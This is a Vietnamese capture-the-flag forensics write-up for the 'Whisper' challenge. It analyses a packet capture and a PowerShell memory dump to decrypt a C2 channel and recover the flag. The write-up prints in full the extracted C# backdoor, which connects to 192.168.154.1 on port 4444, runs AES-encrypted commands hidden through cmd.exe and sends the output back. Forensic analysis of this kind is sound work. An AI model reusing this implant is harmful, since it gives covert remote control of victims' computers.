# WannaGame_Freshman_2026 - Whisper

## Description

<img width="1375" height="549" alt="image" src="https://github.com/user-attachments/assets/33297ad9-4e7f-46f6-a725-efaa5a88bf9f" />

Tại `chall.pcapng`, có các packet có dấu hiệu của RCE với port 4444 của `192.168.154.1`.

Dựa vào kịch bản, các hoạt động xâm nhập được thực hiện thông qua `powershell.exe`. 

Có thể attacker đã sử dụng kỹ thuật `Code Injection` vào `powershell` để `powershell` thực thi payload (RCE với port 4444 của `192.168.154.1`) như ý muốn.

Trích xuất từ `powershell.exe.dmp` dựa vào `port 4444` và `192.168.154.1` (attacker), sử dụng `strings` và `grep` để capture lại các hoạt động script liên quan

Ta trích xuất được từ `powershell.exe.dmp` như sau

```python
using System.Net;
using System.Net.Sockets;
using System.Threading;
using System.Security.Cryptography;
using System.Text;
namespace cc
    public class Program
    {
        public static void Main()
        {
            while(true)
            {
                var seconds = GetRandomSeconds();
                Connect("192.168.154.1");
                Thread.Sleep(seconds);
            }

        }
        static readonly byte[] Key = Encoding.UTF8.GetBytes("55e6cfb80a7bb381e87f56cf30a84735");
        static readonly byte[] IV = Encoding.UTF8.GetBytes("758f025d03c3ed7a");
        static string Encrypt(byte[] msg)
        {
            using (Aes aes = Aes.Create())
            {
                aes.Key = Key;
                aes.IV = IV;
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;
                using (ICryptoTransform encryptor = aes.CreateEncryptor())
                {
                    byte[] encrypted = encryptor.TransformFinalBlock(msg, 0, msg.Length);
                    return Convert.ToBase64String(encrypted);
                }
            }
        }
        static string Decrypt(string cipherTextBase64)
        {
            using (Aes aes = Aes.Create())
            {
                aes.Key = Key;
                aes.IV = IV;
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;
                byte[] cipherBytes = Convert.FromBase64String(cipherTextBase64);
                using (ICryptoTransform decryptor = aes.CreateDecryptor())
                {
                    byte[] decryptedBytes = decryptor.TransformFinalBlock(cipherBytes, 0, cipherBytes.Length);
                    return Encoding.ASCII.GetString(decryptedBytes);
                }
            }
        }
        public static string Exec(string cmd)
        {
            System.Diagnostics.Process process = new System.Diagnostics.Process();
            System.Diagnostics.ProcessStartInfo startInfo = new System.Diagnostics.ProcessStartInfo();
            startInfo.WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden;
            startInfo.FileName = "cmd.exe";
            startInfo.Arguments = "/c " + cmd;
            startInfo.UseShellExecute = false;
            process.StartInfo = startInfo;
            process.StartInfo.RedirectStandardOutput = true;
            process.Start();
            string output = process.StandardOutput.ReadToEnd();
            process.WaitForExit();
            return output;
        }
        public static void Connect(string server)
        {
            Int32 port = 4444;
            TcpClient tcpClient = new TcpClient(server, port);
            NetworkStream stream = tcpClient.GetStream();
            var data = new Byte[256];
            String cmd = String.Empty;
            Int32 bytes = stream.Read(data, 0, data.Length);
            cmd = System.Text.Encoding.ASCII.GetString(data, 0, bytes);
            Console.WriteLine(cmd);
            var cmdOutput = Exec(Decrypt(cmd));
            byte[] msg = System.Text.Encoding.ASCII.GetBytes(cmdOutput);
            string cipherText = Encrypt(msg);
            byte[] msg_send = System.Text.Encoding.UTF8.GetBytes(cipherText);
            stream.Write(msg_send, 0, msg_send.Length);
            stream.Close();
            tcpClient.Close();
        }
        public static int GetRandomSeconds()
        {
            Random rand = new Random();
            return rand.Next(10000);
        }
    }
```

Dựa vào hàm `Connect()` và `Decrypt()`, luồng giao tiếp giữa máy nạn nhân và attacker đã bị mã hóa bằng thuật toán `aes-cbc`, sau đó encode `base64`.

Ta đã có `KEY` và `IV` nên mình có thể decrypt được luồng giao tiếp đó
```
static readonly byte[] Key = Encoding.UTF8.GetBytes("55e6cfb80a7bb381e87f56cf30a84735");
static readonly byte[] IV = Encoding.UTF8.GetBytes("758f025d03c3ed7a");
```

Thử decrypt từng packet với flag `[PSH, ACK]` tại quá trình RCE, thu được flag

<img width="1532" height="633" alt="image" src="https://github.com/user-attachments/assets/c51e8857-1f1e-42ed-9264-eaefb8fc48e5" />




